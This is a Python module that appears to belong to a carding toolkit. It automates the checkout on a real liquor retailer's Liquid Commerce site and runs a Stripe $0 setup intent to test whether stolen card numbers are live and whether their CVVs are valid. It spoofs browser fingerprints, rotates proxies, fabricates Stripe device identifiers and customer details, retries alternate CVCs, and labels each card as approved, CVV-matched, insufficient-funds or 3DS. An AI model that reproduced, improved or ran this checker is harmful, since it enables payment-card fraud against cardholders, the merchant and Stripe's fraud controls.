"""angels_envy.py — Stripe $0 setup-intent via Angels Envy / Liquid checkout.

Replaces the old stripe_2usd flow (/sc command). This flow uses
Stripe setup_intent (off_session) through Liquid's Elements API —
effectively a $0 CVV/auth verification, not a real $2 charge.

Proxy-aware. Token cache lives in data/ when available.

MONTANA-compatible: returns {status, message, result_type, card_info, proxy_ip}.
"""
from __future__ import annotations

import json
import logging
import os
import re
import time
import uuid
from pathlib import Path
from typing import Any
from urllib.parse import urlencode

from curl_cffi import requests as http
from curl_cffi import __version__ as CURL_CFFI_VERSION

try:
    from gates.luma import (
        get_cached_bin_info,
        get_available_proxy,
        format_proxy_for_requests,
        get_proxy_display_name,
        release_proxy,
    )
except Exception:
    def get_cached_bin_info(_): return {}
    def get_available_proxy(ip_only=False): return None
    def format_proxy_for_requests(_): return None
    def get_proxy_display_name(p): return p
    def release_proxy(p): pass

logger = logging.getLogger("angels_envy")

# ── Constants ─────────────────────────────────────────────────
STRIPE_CONFIRMATION_URL = "https://api.stripe.com/v1/confirmation_tokens"
STRIPE_JS_VERSION = os.environ.get("STRIPE_JS_VERSION", "7e9062bdeb")
STRIPE_API_VERSION = os.environ.get("STRIPE_API_VERSION", "2025-03-31.basil")

# Token cache: prefer MONTANATA/data/ if it exists, else next to file
_HERE = Path(__file__).resolve()
_ROOT = _HERE.parent.parent.parent
_DATA = _ROOT / "data"
if _DATA.is_dir():
    TOKEN_CACHE_FILE = _DATA / "stripeau_tokens.json"
else:
    TOKEN_CACHE_FILE = _HERE.parent / "stripeau_tokens.json"

TOKEN_REFRESH_MARGIN_MS = 120_000

SITE_ORIGIN = "https://www.angelsenvy.com"
CHECKOUT_REFERER = f"{SITE_ORIGIN}/us/en/shop-checkout/"
CHECKOUT_PAGE = f"{SITE_ORIGIN}/us/en/shop-checkout/"
SHOP_REFERER = f"{SITE_ORIGIN}/us/en/shop-online/"

LIQUID_AUTH_API = "https://api.liquidcommerce.cloud/api/authentication"
LIQUID_CART_API = "https://api.liquidcommerce.cloud/api/cart/update"
LIQUID_ELEMENTS = "https://elements-services-production-948630220003.us-central1.run.app"

LIQUID_CART_API_KEY = "6d8dcdca8d0eb9fd32a57f91000f576b"
LIQUID_ELEMENTS_PK = (
    "pk_cf9e13a861025017db9c4907_b02813261153d454ee657d43f7b23fd3f713c6138bd5fd57078cdcdde37dba80"
)
LIQUID_SDK_VERSION = "2.7.42"
LIQUID_SDK_REF = CHECKOUT_REFERER

CURL_CFFI_CANDIDATES = (
    "chrome131", "chrome124", "chrome120", "chrome110",
    "chrome107", "edge101", "edge99",
)

HttpSession = Any
UA = ""
SEC_CH_UA = ""
ACTIVE_IMPERSONATE = ""
_ACTIVE_PROXIES: dict | None = None


def _ret(status, message, result_type, card_info, proxy_display):
    return {"status": status, "message": message, "result_type": result_type,
            "card_info": card_info, "proxy_ip": proxy_display}


def _bin_info(cc):
    try:
        b = get_cached_bin_info(cc)
        return {
            "scheme": b.get("brand", "Unknown"),
            "type": b.get("type", "Unknown"),
            "country_full_name": b.get("country_name", "Unknown"),
            "country_flag": b.get("country_flag", "🌍"),
            "bank_name": b.get("bank", "Unknown"),
            "level": b.get("level", "Unknown"),
            "bin_format": b.get("bin_format", f"{cc[:6]} - Unknown"),
        }
    except Exception:
        return {}


def _profile_for_impersonate(impersonate: str) -> dict[str, str]:
    m = re.match(r"^(chrome|edge)(\d+)", impersonate)
    if m:
        kind, ver = m.group(1), m.group(2)
        if kind == "chrome":
            ua = (f"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                  f"(KHTML, like Gecko) Chrome/{ver}.0.0.0 Safari/537.36")
            sec = f'"Chromium";v="{ver}", "Google Chrome";v="{ver}", "Not_A Brand";v="24"'
        else:
            ua = (f"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                  f"(KHTML, like Gecko) Chrome/{ver}.0.0.0 Safari/537.36 Edg/{ver}.0.0.0")
            sec = f'"Chromium";v="{ver}", "Microsoft Edge";v="{ver}", "Not_A Brand";v="24"'
        return {"impersonate": impersonate, "ua": ua, "sec_ch_ua": sec}
    return {
        "impersonate": impersonate,
        "ua": ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
               "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"),
        "sec_ch_ua": '"Chromium";v="131", "Google Chrome";v="131", "Not_A Brand";v="24"',
    }


def _apply_browser_profile(profile: dict[str, str]) -> None:
    global UA, SEC_CH_UA, ACTIVE_IMPERSONATE
    UA = profile["ua"]
    SEC_CH_UA = profile["sec_ch_ua"]
    ACTIVE_IMPERSONATE = profile["impersonate"]


def _probe_one_impersonate(impersonate: str, proxies: dict | None = None) -> bool:
    try:
        s = http.Session(impersonate=impersonate)
        if proxies:
            s.proxies = proxies
        r = s.get(CHECKOUT_PAGE, timeout=25, allow_redirects=True)
        return r.status_code < 500
    except Exception:
        return False


def discover_curl_cffi_browsers(force: bool = False) -> list[str]:
    cache = _load_token_cache()
    block = cache.get("curl_cffi") or {}
    if (not force and block.get("version") == CURL_CFFI_VERSION and block.get("supported")):
        return list(block["supported"])

    supported: list[str] = []
    for imp in CURL_CFFI_CANDIDATES:
        if _probe_one_impersonate(imp):
            supported.append(imp)
            logger.info(f"curl_cffi ok: {imp}")
        else:
            logger.info(f"curl_cffi skip: {imp}")
    if not supported:
        raise RuntimeError(
            f"No curl_cffi profile works. Tried: {', '.join(CURL_CFFI_CANDIDATES)}")

    cache["curl_cffi"] = {"version": CURL_CFFI_VERSION, "supported": supported}
    _save_token_cache(cache)
    return supported


def pick_rotated_browser(supported: list[str]) -> dict[str, str]:
    cache = _load_token_cache()
    idx = int(cache.get("browser_rotate_idx") or 0)
    impersonate = supported[idx % len(supported)]
    cache["browser_rotate_idx"] = (idx + 1) % len(supported)
    cache["last_impersonate"] = impersonate
    _save_token_cache(cache)
    return _profile_for_impersonate(impersonate)


def make_http_session(impersonate: str, proxies: dict | None = None) -> HttpSession:
    s = http.Session(impersonate=impersonate)
    if proxies:
        s.proxies = proxies
    return s


def init_http_client(proxies: dict | None = None) -> tuple[HttpSession, HttpSession]:
    force = os.environ.get("STRIPEAU_PROBE_BROWSERS", "").strip() in ("1", "true", "yes")
    supported = discover_curl_cffi_browsers(force=force)
    profile = pick_rotated_browser(supported)
    _apply_browser_profile(profile)
    # Soft preflight — failure is non-fatal, the real request will tell
    if not _probe_one_impersonate(ACTIVE_IMPERSONATE, proxies=proxies):
        logger.warning(f"preflight failed for {ACTIVE_IMPERSONATE}, continuing")
    logger.info(f"browser rotate: {ACTIVE_IMPERSONATE} (curl_cffi {CURL_CFFI_VERSION})")
    return (make_http_session(ACTIVE_IMPERSONATE, proxies),
            make_http_session(ACTIVE_IMPERSONATE, proxies))


def _optional_sec_ch() -> dict[str, str]:
    if not SEC_CH_UA:
        return {}
    return {"sec-ch-ua": SEC_CH_UA, "sec-ch-ua-mobile": "?0",
            "sec-ch-ua-platform": '"Windows"'}


def _browser_nav_headers() -> dict[str, str]:
    return {
        "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8",
        "accept-language": "en-US,en;q=0.9",
        "cache-control": "no-cache", "pragma": "no-cache",
        "referer": SHOP_REFERER, **_optional_sec_ch(),
        "sec-fetch-dest": "document", "sec-fetch-mode": "navigate",
        "sec-fetch-site": "same-origin", "sec-fetch-user": "?1",
        "upgrade-insecure-requests": "1", "user-agent": UA,
    }


def _liquid_obf_headers() -> dict[str, str]:
    return {
        "accept": "*/*", "accept-language": "en-US,en;q=0.9",
        "cache-control": "no-cache", "content-type": "application/json",
        "origin": SITE_ORIGIN, "pragma": "no-cache", "priority": "u=1, i",
        "referer": f"{SITE_ORIGIN}/", **_optional_sec_ch(),
        "sec-fetch-dest": "empty", "sec-fetch-mode": "cors",
        "sec-fetch-site": "cross-site", "user-agent": UA,
        "x-liquid-api-key": LIQUID_CART_API_KEY, "x-liquid-api-obf": "true",
    }


def _now_ms() -> int:
    return int(time.time() * 1000)


def _load_token_cache() -> dict:
    if not TOKEN_CACHE_FILE.is_file():
        return {}
    try:
        return json.loads(TOKEN_CACHE_FILE.read_text(encoding="utf-8"))
    except (json.JSONDecodeError, OSError):
        return {}


def _save_token_cache(cache: dict) -> None:
    try:
        TOKEN_CACHE_FILE.write_text(json.dumps(cache, indent=2), encoding="utf-8")
    except Exception as e:
        logger.warning(f"save token cache: {e}")


def _token_valid(exp_ms: int) -> bool:
    return bool(exp_ms) and exp_ms > _now_ms() + TOKEN_REFRESH_MARGIN_MS


def cart_authenticate(session: HttpSession) -> str:
    cache = _load_token_cache()
    cached = (cache.get("cart_token") or "").strip()
    exp = int(cache.get("cart_exp") or 0)
    if cached and _token_valid(exp):
        return cached

    resp = session.get(LIQUID_AUTH_API, headers=_liquid_obf_headers(), timeout=60)
    _raise_api(resp, "cart/authentication")
    data = resp.json().get("data") or {}
    token = data.get("token")
    if not token:
        raise RuntimeError(f"cart/authentication: no token in {resp.text[:300]}")
    cache["cart_token"] = token
    cache["cart_exp"] = int(data.get("exp") or (_now_ms() + 86_400_000))
    _save_token_cache(cache)
    return token


def _liquid_cart_headers(cart_token: str) -> dict[str, str]:
    return {
        **_liquid_obf_headers(),
        "accept": "application/json",
        "authorization": f"Bearer {cart_token}",
        "x-liquid-api-sdk": "true",
    }


def _liquid_elements_headers(*, access_token: str | None = None,
                              ud_id: str | None = None) -> dict[str, str]:
    ts = str(int(time.time() * 1000))
    h = {
        "accept": "*/*", "accept-language": "en-US,en;q=0.9",
        "cache-control": "no-cache", "content-type": "application/json",
        "origin": SITE_ORIGIN, "pragma": "no-cache", "priority": "u=1, i",
        "referer": f"{SITE_ORIGIN}/", **_optional_sec_ch(),
        "sec-fetch-dest": "empty", "sec-fetch-mode": "cors",
        "sec-fetch-site": "cross-site", "user-agent": UA,
        "x-liquid-api-env": "production",
        "x-liquid-api-key": LIQUID_ELEMENTS_PK,
        "x-liquid-api-sdk": LIQUID_SDK_REF,
        "x-liquid-sdk-version": LIQUID_SDK_VERSION,
        "x-liquid-timestamp": ts,
        "x-liquid-ud-id": ud_id or "unknown",
    }
    if access_token:
        h["authorization"] = f"Bearer {access_token}"
    return h


def _stripe_device_ids() -> dict[str, str]:
    cache = _load_token_cache()
    stripe = cache.get("stripe") or {}
    if not isinstance(stripe, dict):
        stripe = {}

    def _get(key: str, factory) -> str:
        val = (stripe.get(key) or "").strip()
        if not val:
            val = factory()
            stripe[key] = val
        return val

    ids = {
        "client_session_id": _get("client_session_id", lambda: str(uuid.uuid4())),
        "elements_session_id": _get("elements_session_id",
            lambda: f"elements_session_{uuid.uuid4().hex[:12]}"),
        "elements_config_id": _get("elements_config_id", lambda: str(uuid.uuid4())),
        "guid": _get("guid", lambda: f"{uuid.uuid4().hex}{uuid.uuid4().hex[:8]}"),
        "muid": _get("muid", lambda: f"{uuid.uuid4().hex}{uuid.uuid4().hex[:8]}"),
        "sid": _get("sid", lambda: f"{uuid.uuid4().hex}{uuid.uuid4().hex[:8]}"),
    }
    cache["stripe"] = stripe
    _save_token_cache(cache)
    return ids


def _stripe_payment_user_agent() -> str:
    return (f"stripe.js/{STRIPE_JS_VERSION}; stripe-js-v3/{STRIPE_JS_VERSION}; payment-element")


def _stripe_headers() -> dict[str, str]:
    return {
        "accept": "application/json", "accept-language": "en-US,en;q=0.9",
        "cache-control": "no-cache",
        "content-type": "application/x-www-form-urlencoded",
        "origin": "https://js.stripe.com", "pragma": "no-cache", "priority": "u=1, i",
        "referer": "https://js.stripe.com/", **_optional_sec_ch(),
        "sec-fetch-dest": "empty", "sec-fetch-mode": "cors",
        "sec-fetch-site": "same-site", "user-agent": UA,
    }


def build_stripe_confirmation_body(*, stripe_pk: str, number: str, exp_month: str,
                                    exp_year: str, cvc: str, billing_zip: str = "10005",
                                    time_on_page: str = "66430") -> str:
    ids = _stripe_device_ids()
    card = re.sub(r"\D", "", number)
    meta = "payment_method_data[client_attribution_metadata]"
    client_meta = "client_attribution_metadata"
    hcaptcha = (os.environ.get("STRIPE_HCAPTCHA") or "").strip()

    fields: list[tuple[str, str]] = [
        ("payment_method_data[allow_redisplay]", "always"),
        ("payment_method_data[billing_details][name]", "Guest"),
        ("payment_method_data[billing_details][address][country]", "US"),
        ("payment_method_data[billing_details][address][postal_code]", billing_zip),
        ("payment_method_data[type]", "card"),
        ("payment_method_data[card][number]", card),
        ("payment_method_data[card][cvc]", cvc),
        ("payment_method_data[card][exp_year]", exp_year),
        ("payment_method_data[card][exp_month]", exp_month),
        ("payment_method_data[pasted_fields]", "number"),
        ("payment_method_data[payment_user_agent]", _stripe_payment_user_agent()),
        ("payment_method_data[referrer]", f"{SITE_ORIGIN}/"),
        ("payment_method_data[time_on_page]", time_on_page),
        (f"{meta}[client_session_id]", ids["client_session_id"]),
        (f"{meta}[merchant_integration_source]", "elements"),
        (f"{meta}[merchant_integration_subtype]", "payment-element"),
        (f"{meta}[merchant_integration_version]", "2021"),
        (f"{meta}[payment_intent_creation_flow]", "standard"),
        (f"{meta}[payment_method_selection_flow]", "automatic"),
        (f"{meta}[elements_session_id]", ids["elements_session_id"]),
        (f"{meta}[elements_session_config_id]", ids["elements_config_id"]),
        (f"{meta}[merchant_integration_additional_elements][0]", "payment"),
        ("payment_method_data[guid]", ids["guid"]),
        ("payment_method_data[muid]", ids["muid"]),
        ("payment_method_data[sid]", ids["sid"]),
    ]
    if hcaptcha:
        fields.append(("payment_method_data[radar_options][hcaptcha_token]", hcaptcha))
    fields.extend([
        ("setup_future_usage", "off_session"),
        ("shipping[name]", "Guest"),
        ("shipping[address][country]", "US"),
        (f"{client_meta}[client_session_id]", ids["client_session_id"]),
        (f"{client_meta}[merchant_integration_source]", "elements"),
        (f"{client_meta}[merchant_integration_subtype]", "payment-element"),
        (f"{client_meta}[merchant_integration_version]", "2021"),
        (f"{client_meta}[payment_intent_creation_flow]", "standard"),
        (f"{client_meta}[payment_method_selection_flow]", "automatic"),
        (f"{client_meta}[elements_session_id]", ids["elements_session_id"]),
        (f"{client_meta}[elements_session_config_id]", ids["elements_config_id"]),
        (f"{client_meta}[merchant_integration_additional_elements][0]", "payment"),
        ("key", stripe_pk),
        ("_stripe_version", STRIPE_API_VERSION),
    ])
    return urlencode(fields)


def _stripe_post_confirmation(stripe_session: HttpSession, body: str) -> Any:
    return stripe_session.post(STRIPE_CONFIRMATION_URL, headers=_stripe_headers(),
                                data=body, timeout=60)


def stripe_confirmation_token(stripe_session: HttpSession, *, stripe_pk: str,
                               number: str, exp_month: str, exp_year: str,
                               cvc: str) -> str:
    override = (os.environ.get("STRIPE_CONFIRMATION_BODY") or "").strip()
    card = re.sub(r"\D", "", number)
    cvc = re.sub(r"\D", "", cvc)

    def _attempt(cvc_value: str) -> Any:
        body = override or build_stripe_confirmation_body(
            stripe_pk=stripe_pk, number=card, exp_month=exp_month,
            exp_year=exp_year, cvc=cvc_value)
        return _stripe_post_confirmation(stripe_session, body)

    resp = _attempt(cvc)
    j = resp.json() if resp.content else {}
    err = j.get("error") or {}
    if err.get("code") == "invalid_cvc" and len(card) == 15 and len(cvc) >= 3:
        alts = []
        if len(cvc) == 4:
            alts.extend([cvc[:3], cvc.rstrip("0")])
        alts = [a for a in dict.fromkeys(alts) if a and a != cvc]
        for alt in alts:
            resp = _attempt(alt)
            j = resp.json() if resp.content else {}
            err = j.get("error") or {}
            if not err:
                break

    if err:
        raise RuntimeError(f"stripe: {err.get('message')} "
                           f"[{err.get('code') or err.get('type')}]")
    tok = j.get("id")
    if not tok:
        raise RuntimeError(f"stripe confirmation_tokens: no id in {j}")
    return tok


def _raise_api(resp: Any, step: str) -> None:
    if resp.ok:
        return
    raise RuntimeError(f"{step} HTTP {resp.status_code}: {resp.text[:500]}")


def resolve_ud_id() -> str:
    cache = _load_token_cache()
    ud = (cache.get("ud_id") or "").strip()
    if ud:
        return ud
    ud = f"angel_{uuid.uuid4().hex}"
    cache["ud_id"] = ud
    _save_token_cache(cache)
    return ud


def authenticate_elements(session: HttpSession, ud_id: str) -> tuple[str, int]:
    cache = _load_token_cache()
    cached = (cache.get("elements_token") or "").strip()
    exp = int(cache.get("elements_exp") or 0)
    if cached and _token_valid(exp):
        return cached, exp

    url = f"{LIQUID_ELEMENTS}/api/auth/authenticate"
    resp = session.get(url, headers=_liquid_elements_headers(ud_id=ud_id), timeout=60)
    _raise_api(resp, "authenticate")
    j = resp.json()
    auth = (j.get("data") or {}).get("auth") or {}
    token = auth.get("accessToken")
    exp = int(auth.get("expiration") or 0)
    if not token:
        raise RuntimeError(f"authenticate: no accessToken in {j}")
    cache["ud_id"] = ud_id
    cache["elements_token"] = token
    cache["elements_exp"] = exp
    _save_token_cache(cache)
    return token, exp


def _parse_card_line(card_input: str) -> tuple[str, str, str, str]:
    parts = re.split(r"[|/]", card_input.strip())
    if len(parts) < 4:
        raise ValueError("CARD format: number|mm|yy|cvv")
    cc, mm, yy, cvc = parts[0], parts[1], parts[2], parts[3]
    cc = re.sub(r"\D", "", cc)
    if len(yy) == 4:
        yy = yy[2:]
    return cc, mm, yy, cvc


def _run_check(card_input: str, proxies: dict | None = None) -> dict:
    """Full Angels Envy / Liquid checkout. Returns raw status dict."""
    wall = time.perf_counter()
    browser = ""

    try:
        merchant, stripe = init_http_client(proxies=proxies)
        browser = ACTIVE_IMPERSONATE
        cc, mm, yy, cvc = _parse_card_line(card_input)
        ud_id = resolve_ud_id()

        merchant.get(CHECKOUT_PAGE, headers=_browser_nav_headers(), timeout=60)
        cart_token = cart_authenticate(merchant)

        cart_payload = {
            "id": "",
            "items": [{
                "partNumber": "00850047003003_6735387e5da29bac0eb7a450",
                "fulfillmentId": "6844794b44492e2616931842",
                "quantity": 1,
            }],
            "loc": {"address": {
                "one": "10065 East Harvard Avenue", "two": "", "city": "Denver",
                "state": "CO", "zip": "80231", "country": "US",
            }},
            "refresh": False,
        }
        cart_resp = merchant.post(LIQUID_CART_API, headers=_liquid_cart_headers(cart_token),
                                   json=cart_payload, timeout=60)
        _raise_api(cart_resp, "cart/update")
        cart = cart_resp.json().get("cart") or {}
        cart_id = cart.get("id")
        if not cart_id:
            raise RuntimeError(f"cart/update: no cart id in {cart_resp.json()}")

        access_token, _exp = authenticate_elements(merchant, ud_id)

        sess_resp = merchant.post(
            f"{LIQUID_ELEMENTS}/api/checkout/payment/session",
            headers=_liquid_elements_headers(access_token=access_token, ud_id=ud_id),
            json={"cartId": cart_id}, timeout=60)
        _raise_api(sess_resp, "payment/session")
        sess_j = sess_resp.json()
        secret = (sess_j.get("data") or {}).get("secret") or ""
        stripe_pk = (sess_j.get("data") or {}).get("key") or ""

        match = re.match(r"^(seti_[A-Za-z0-9]+)_secret_", secret)
        setup_intent_id = match.group(1) if match else None
        if not setup_intent_id:
            raise RuntimeError(f"could not parse setup_intent from secret: {secret[:40]}")

        prepare_resp = merchant.post(
            f"{LIQUID_ELEMENTS}/api/checkout/prepare",
            headers=_liquid_elements_headers(access_token=access_token, ud_id=ud_id),
            json={"cartId": cart_id, "customer": {
                "firstName": "Matt", "lastName": "Henry",
                "email": "jddsi91933@minitts.net",
                "phone": "(828) 476-8648", "birthDate": "09/04/2000", "company": "",
            }}, timeout=60)
        _raise_api(prepare_resp, "checkout/prepare")
        prepare_j = prepare_resp.json()
        checkout_token = (prepare_j.get("data") or {}).get("token")
        if not checkout_token:
            raise RuntimeError(f"prepare: no token in {prepare_j}")

        if not stripe_pk:
            raise RuntimeError("payment/session returned no Stripe publishable key")
        conf_tok = stripe_confirmation_token(stripe, stripe_pk=stripe_pk, number=cc,
                                              exp_month=mm, exp_year=yy, cvc=cvc)

        confirm_resp = merchant.post(
            f"{LIQUID_ELEMENTS}/api/checkout/payment/confirm",
            headers=_liquid_elements_headers(access_token=access_token, ud_id=ud_id),
            json={"confirmationTokenId": conf_tok,
                  "setupIntentId": setup_intent_id,
                  "checkoutToken": checkout_token},
            timeout=60)
        if confirm_resp.ok:
            return {"status": "CHARGED", "message": confirm_resp.text[:500],
                    "browser": browser, "cart_id": cart_id,
                    "time_taken": round(time.perf_counter() - wall, 2)}
        msg = confirm_resp.text
        if confirm_resp.status_code in (402, 503) or "declined" in msg.lower():
            return {"status": "DECLINED", "message": msg[:500],
                    "browser": browser, "cart_id": cart_id,
                    "time_taken": round(time.perf_counter() - wall, 2)}
        _raise_api(confirm_resp, "checkout/payment/confirm")
    except Exception as exc:
        err = str(exc)
        st = "ERROR"
        low = err.lower()
        if any(k in low for k in ("invalid_cvc", "incorrect_cvc", "card_declined",
                                   "insufficient", "expired", "declined")):
            st = "DECLINED"
        return {"status": st, "message": err[:500],
                "browser": browser or ACTIVE_IMPERSONATE,
                "time_taken": round(time.perf_counter() - wall, 2)}
    return {"status": "ERROR", "message": "unknown", "browser": browser,
            "time_taken": round(time.perf_counter() - wall, 2)}


def _classify(result: dict) -> tuple[str, str, str]:
    """Map raw run_check result to (status, result_type, message)."""
    st = result.get("status", "ERROR")
    msg = result.get("message", "") or ""
    low = msg.lower()

    if st == "CHARGED":
        # Setup intent success = card live, CVV verified
        return "approved", "CVV", "Approved — card verified"

    if st == "DECLINED":
        if "invalid_cvc" in low or "incorrect_cvc" in low or "security code" in low:
            return "approved", "CCN", "Incorrect CVC/CVV"
        if "insufficient" in low or "not enough" in low:
            return "approved", "INSUFFICIENT_FUNDS", "Insufficient Funds"
        if "expired" in low:
            return "approved", "EXPIRED", "Card Expired"
        if "3d_secure" in low or "requires_action" in low or "authentication" in low:
            return "approved", "OTP", "3DS Required"
        # Generic card_declined
        return "declined", "DECLINED", msg[:150] or "Card Declined"

    return "error", "ERROR", msg[:150] or "Unknown error"


def stripe_2usd_check(ccx, proxy_str=None):
    """Angels Envy / Liquid setup-intent flow — MONTANA-compatible dict.

    proxy_str == ""       → Direct forced
    proxy_str == None     → auto-pick from pool
    proxy_str == "ip:port" → specific proxy
    """
    using_default = False
    if proxy_str == "":
        proxy_str = None
    elif not proxy_str:
        proxy_str = get_available_proxy(ip_only=True)
        using_default = bool(proxy_str)

    proxy_display = "Direct"
    if proxy_str:
        try:
            proxy_display = get_proxy_display_name(proxy_str)
        except Exception:
            proxy_display = proxy_str

    # Parse card
    try:
        parts = re.split(r"[|/]", str(ccx).strip())
        if len(parts) < 4:
            return _ret("declined", "INVALID_FORMAT", "ERROR", {}, proxy_display)
        cc = re.sub(r"\D", "", parts[0])
        mm = parts[1].strip().zfill(2)
        yy = parts[2].strip()
        if len(yy) == 4:
            yy = yy[2:]
        cvc = re.sub(r"\D", "", parts[3])
        if not (13 <= len(cc) <= 19):
            return _ret("declined", "Invalid card number", "ERROR", {}, proxy_display)
    except Exception:
        return _ret("declined", "INVALID_FORMAT", "ERROR", {}, proxy_display)

    card_info = _bin_info(cc)

    # Convert proxy to curl_cffi dict
    proxies = None
    if proxy_str:
        try:
            p = format_proxy_for_requests(proxy_str)
            if p:
                proxies = p
        except Exception:
            pass

    try:
        raw = _run_check(f"{cc}|{mm}|{yy}|{cvc}", proxies=proxies)
    except Exception as e:
        return _ret("error", str(e)[:120], "ERROR", card_info, proxy_display)
    finally:
        if using_default and proxy_str:
            try:
                release_proxy(proxy_str)
            except Exception:
                pass

    status, rt, msg = _classify(raw)
    logger.info(f"[angels_envy] {cc[:6]}*** → {raw.get('status')} | "
                f"rt={rt} msg={msg[:80]}")
    return _ret(status, msg, rt, card_info, proxy_display)


if __name__ == "__main__":
    import sys, json
    raw = sys.argv[1] if len(sys.argv) > 1 else input("CC|MM|YY|CVV: ").strip()
    px = sys.argv[2] if len(sys.argv) > 2 else None
    logging.basicConfig(level=logging.INFO)
    print(json.dumps(stripe_2usd_check(raw, px), indent=2, ensure_ascii=False))